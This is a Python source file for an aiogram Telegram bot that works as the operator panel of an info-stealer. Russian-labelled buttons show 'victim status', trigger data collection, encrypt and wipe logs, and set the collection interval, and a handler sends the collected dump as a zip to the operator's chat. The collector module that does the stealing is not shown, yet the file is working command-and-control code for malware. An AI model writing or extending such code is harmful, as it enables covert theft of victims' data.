# bot.py
import asyncio
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import ReplyKeyboardMarkup, KeyboardButton
from config import BOT_TOKEN, ADMIN_ID
import collector, encryption, sender

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

MAIN_KB = ReplyKeyboardMarkup(
    keyboard=[
        [KeyboardButton(text="📊 Статус жертвы")],
        [KeyboardButton(text="📦 Собрать сейчас")],
        [KeyboardButton(text="🔐 Зашифровать логи")],
        [KeyboardButton(text="⏱ Интервал"), KeyboardButton(text="🗂 Топик")],
        [KeyboardButton(text="🧹 Очистить")],
        [KeyboardButton(text="🛑 Стоп сбор")],
        [KeyboardButton(text="▶️ Старт сбор")],
    ],
    resize_keyboard=True,
    one_time_keyboard=False,
    input_field_placeholder="команда..."
)

def is_admin(msg):
    return msg.from_user and msg.from_user.id == ADMIN_ID

@dp.message(Command("start"))
async def cmd_start(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("stealer online. кнопки внизу.", reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "📊 Статус жертвы")
async def btn_status(msg):
    if not is_admin(msg):
        return
    await msg.answer(collector.status(), reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "📦 Собрать сейчас")
async def btn_collect(msg):
    if not is_admin(msg):
        return
    await msg.answer("сбор...", reply_markup=MAIN_KB)
    data = collector.collect_all()
    if collector._state["encrypt"]:
        data = encryption.encrypt(data)
    await sender.send_zip(bot, msg.chat.id, data, "dump")

@dp.message(lambda m: m.text == "🔐 Зашифровать логи")
async def btn_encrypt(msg):
    if not is_admin(msg):
        return
    collector.set_encrypt(True)
    await msg.answer("шифрование вкл", reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "⏱ Интервал")
async def btn_interval(msg):
    if not is_admin(msg):
        return
    await msg.answer(f"текущий: {collector._state['interval']} мин. напиши число:",
                     reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "🗂 Топик")
async def btn_topic(msg):
    if not is_admin(msg):
        return
    await msg.answer("напиши id топика:", reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "🧹 Очистить")
async def btn_clean(msg):
    if not is_admin(msg):
        return
    collector.clear_logs()
    await msg.answer("логи очищены", reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "🛑 Стоп сбор")
async def btn_stop(msg):
    if not is_admin(msg):
        return
    collector.set_running(False)
    await msg.answer("стоп", reply_markup=MAIN_KB)

@dp.message(lambda m: m.text == "▶️ Старт сбор")
async def btn_start(msg):
    if not is_admin(msg):
        return
    collector.set_running(True)
    await msg.answer("старт", reply_markup=MAIN_KB)

@dp.message()
async def text_handler(msg):
    if not is_admin(msg):
        return
    t = (msg.text or "").strip()
    if t.isdigit():
        collector.set_interval(int(t))
        await msg.answer(f"интервал: {t}", reply_markup=MAIN_KB)
    else:
        collector.set_topic(t)
        await msg.answer(f"топик: {t}", reply_markup=MAIN_KB)

async def start_bot():
    await dp.start_polling(bot)
